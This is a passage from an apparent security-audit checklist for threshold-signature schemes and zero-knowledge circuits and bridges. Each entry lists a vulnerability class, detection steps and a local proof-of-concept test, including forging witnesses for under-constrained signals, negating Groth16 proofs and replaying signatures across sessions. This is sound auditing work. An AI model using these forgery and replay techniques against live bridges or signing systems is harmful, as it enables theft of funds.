- **Finds:** when a subset signs (exclusions/reshares), the party rebuilds the WRONG Ks/save-data subset (crash, wrong share index, silent mis-sign), OR duplicate/degenerate pubkeys inflate the quorum count so a below-threshold set signs.
- **Detection steps:** 1. Locate the subset build (`BuildLocalSaveDataSubset(key, party.IDs())`) + `PrepareForSigning`. 2. Does `len(ks)` match the active party count (the tss-lib exclusion panic class)? 3. Are party IDs deduplicated before counting quorum? 4. On reshare/exclusion, is each active share index correctly remapped? 5. Blame/exclusion + safety-valve: does exclusion drop the committee below threshold silently?
- **RUN-IT:** run signing with an excluded party / a duplicate pubkey; assert it signs correctly with the right subset OR safely aborts (never a wrong sig, never a crash, never below-threshold quorum).

### E18a.7 — Transcript / session / chain-id domain separation
- **Finds:** the signing transcript/challenge isn't bound to session-id / chain-id / message context → a signature or round message from one context is replayable in another (cross-chain / cross-session), or concurrent sessions interfere.
- **Detection steps:** 1. Is the Fiat-Shamir challenge / ssid computed over ALL context (chain-id, session-id, all commitments, message)? 2. Is a signature bound to the exact message+context it authorizes? 3. Can a round message from session A replay into session B? 4. ssid-divergence: is readiness deterministic?
- **RUN-IT:** replay a valid round message / signature from one session into another; assert rejection.

### E18b — ZK-circuit / proof-system soundness

### E18b.1 — Under-constrained / compute-not-constrain
- **Finds:** a circuit computes a value via ASSIGNMENT (`<--` / unconstrained witness hint) but never adds the CONSTRAINT (`<==`/`===`/assert) that forces it → a malicious prover picks any value for that signal and still gets an accepted proof (forged witness). zkVM guest: a public value is committed but never `assert`ed against the computation.
- **Detection steps:** 1. For every prose relation + public input/output, find the constraint line enforcing it. 2. Grep `<--` and `<==`; every `<--` needs a matching constraining `<==`/`===` (circom `assert` is NOT a constraint). 3. zkVM: every committed value must come from constrained computation, not a free read. 4. Any signal used before constrained?
- **RUN-IT:** craft a witness satisfying all assignments but setting the under-constrained signal wrong; run the prover; assert the verifier ACCEPTS (= soundness break). circomspect flags `<--`-without-`<==`. **For a zkVM guest (SP1/Risc0) there is NO circom syntax — instead diff every `commit`ted public value against the guest's `assert!`/constraint set (a value committed but never asserted against constrained computation is the bug), and run a differential prover with a patched witness that changes an unconstrained committed value, asserting the verifier still accepts.**

### E18b.2 — Public-input / output binding completeness (⊇ E13.13; run together on ZK bridges)
- **Finds:** the verifier doesn't bind/check EVERY public value the consumer trusts, OR the guest commits a value the verifier ignores, OR a value is checked-but-unconstrained / committed-but-unchecked → the trusted output is attacker-controllable.
- **Detection steps:** 1. Enumerate every value the guest commits (the output struct). 2. Enumerate every public value the verifier reads and HOW it binds it (reconstructed from on-chain state before `verifyProof`? checked after?). 3. Build the commitment-vs-verification table; flag every committed-but-unchecked / checked-but-unconstrained field, and every "prev/anchor" value NOT reconstructed from on-chain state (attacker attests an arbitrary prior state). 4. State/storage-root path: is the root a PREVIOUSLY-PROVEN root (bound) or an untrusted param?
- **RUN-IT:** submit a proof attesting an unbound field to an attacker-chosen value; assert the verifier accepts and the consumer acts on it. (Worked example — sp1-helios: prev-header/head/syncCommittee reconstructed from on-chain state (`SP1Helios.sol update():168-170`) and the storage root is a proven `executionStateRoots[blockNumber]` (`verifyStorageSlotsProof():274`) → both bound; `syncCommitteeHash` set-if-unset-no-match-check (`:211-214`) vs `nextSyncCommitteeHash` match-check (`:225-228`) is the review-note asymmetry.)

### E18b.3 — Proof malleability / replay / vkey pinning
- **Finds:** the proof is (a) malleable (Groth16 point negation → a second valid proof, breaking a nullifier/uniqueness assumption), (b) replayable (same (proof, publics) processed twice → double-mint), or (c) verified against an attacker-swappable vkey/program id.
- **Detection steps:** 1. Is (proof/publics/blockNumber) recorded as USED after first accept? 2. Is the vkey immutable or guardian-swappable (is that swap trusted)? 3. Groth16: any uniqueness/nullifier assumption point-negation breaks? 4. Is the proof bound to the exact public inputs (no re-encoding gap)?
- **RUN-IT:** (a) negated proof for the same statement → assert accepted; (b) same proof twice → assert the second acts again; (c) swappable vkey → show a swap that accepts a forgery.

### E18b.4 — Trusted-setup / parameters / curve-point validation
- **Finds:** unverified trusted-setup provenance (toxic-waste assumption), or missing curve-point / subgroup-membership checks on prover-supplied inputs → invalid points (small-subgroup, non-canonical) accepted, breaking soundness.
- **Detection steps:** 1. Is the ceremony/SRS provenance documented + pinned? 2. Are all prover-supplied group elements checked on-curve + correct subgroup? 3. Any pairing input unvalidated? 4. Field elements canonical (< p)?
- **RUN-IT:** submit an off-subgroup / non-canonical point; assert rejection.

### E18b.5 — Field range / boolean constraint / signal-before-constraint
- **Finds:** field elements not range-checked (arithmetic wraps past the prime → an "impossible" value satisfies the relation), booleans not constrained to {0,1} (a "bit" set to 2 flips logic), or a signal consumed before it is constrained.
- **Detection steps:** 1. Every numeric public input: a range/bit-length constraint (no wraparound)? 2. Every boolean/selector: constrained `b*(b-1)===0`? 3. Any comparison/selection assuming a bounded input without enforcing it? 4. Signal used before its constraint line.
- **RUN-IT:** craft a witness with an out-of-range field element / non-boolean selector that still satisfies the constraints; assert the verifier accepts a semantically-wrong statement.

**Cross-cutting:** E18b.2 ⊇ E13.13 — run BOTH on any zk-bridge. E18a.5/E18a.6 are the Trail-of-Bits tss-lib SSS + exclusion classes — run on any custom DKG/TSS. RUN-IT for all E18 = a local differential/property test or a constraint/commitment sweep (valid PoC per PRUNED §5); STRUCTURAL-ABSENCE-UNTESTABLE keeps the tier when params/circuit are unavailable.

